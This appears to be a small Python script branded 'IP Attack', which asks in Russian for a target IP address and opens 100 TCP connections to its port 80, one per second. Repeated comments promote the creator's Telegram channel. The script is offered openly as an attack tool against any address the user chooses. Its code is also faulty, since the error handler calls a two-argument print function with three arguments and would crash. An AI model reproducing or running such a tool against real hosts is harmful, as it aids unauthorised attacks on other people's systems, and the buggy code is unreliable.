import socket
import time

#тгк создателя - @underlif
#тгк создателя - @underlif
#тгк создателя - @underlif

COLOR_CODE = {
    "RESET": "\033[0m",
    "GREEN": "\033[32m",
    "RED": "\033[31m",
    "PURPLE": "\033[95m",
}

banner = '''
                                                                             
 █    ██  ███▄    █ ▓█████▄ ▓█████  ██▀███   ██▓     ██▓  █████▒▓█████ 
 ██  ▓██▒ ██ ▀█   █ ▒██▀ ██▌▓█   ▀ ▓██ ▒ ██▒▓██▒    ▓██▒▓██   ▒ ▓█   ▀ 
▓██  ▒██░▓██  ▀█ ██▒░██   █▌▒███   ▓██ ░▄█ ▒▒██░    ▒██▒▒████ ░ ▒███   
▓▓█  ░██░▓██▒  ▐▌██▒░▓█▄   ▌▒▓█  ▄ ▒██▀▀█▄  ▒██░    ░██░░▓█▒  ░ ▒▓█  ▄ 
▒▒█████▓ ▒██░   ▓██░░▒████▓ ░▒████▒░██▓ ▒██▒░██████▒░██░░▒█░    ░▒████▒
░▒▓▒ ▒ ▒ ░ ▒░   ▒ ▒  ▒▒▓  ▒ ░░ ▒░ ░░ ▒▓ ░▒▓░░ ▒░▓  ░░▓   ▒ ░    ░░ ▒░ ░
░░▒░ ░ ░ ░ ░░   ░ ▒░ ░ ▒  ▒  ░ ░  ░  ░▒ ░ ▒░░ ░ ▒  ░ ▒ ░ ░       ░ ░  ░
 ░░░ ░ ░    ░   ░ ░  ░ ░  ░    ░     ░░   ░   ░ ░    ▒ ░ ░ ░       ░   
   ░              ░    ░       ░  ░   ░         ░  ░ ░             ░  ░
                     ░                                                 
 ▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬
                              IP Attack    

          '''

def print_colored(text, color):
    print(COLOR_CODE[color] + text + COLOR_CODE["RESET"])
#тгк создателя - @underlif
def get_target_ip():
    return input(COLOR_CODE['PURPLE'] + 'Введите ip адрес для атаки: ' + COLOR_CODE['RESET'])

def send_tcp_request(ip, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((ip, port))
        print_colored('[+] Socket connected successfully', 'GREEN')
        sock.close()
    except socket.error as e:
        print_colored('[-] Socket connection failed:', 'RED', e)
#тгк создателя - @underlif
def main():
    print_colored(banner, 'PURPLE')
    ip_address = get_target_ip()
    print()
    port = 80
    num_requests = 100

    for i in range(num_requests):
        send_tcp_request(ip_address, port)
        time.sleep(1)

if __name__ == "__main__":
    main()
#тгк создателя - @underlif
#тгк создателя - @underlif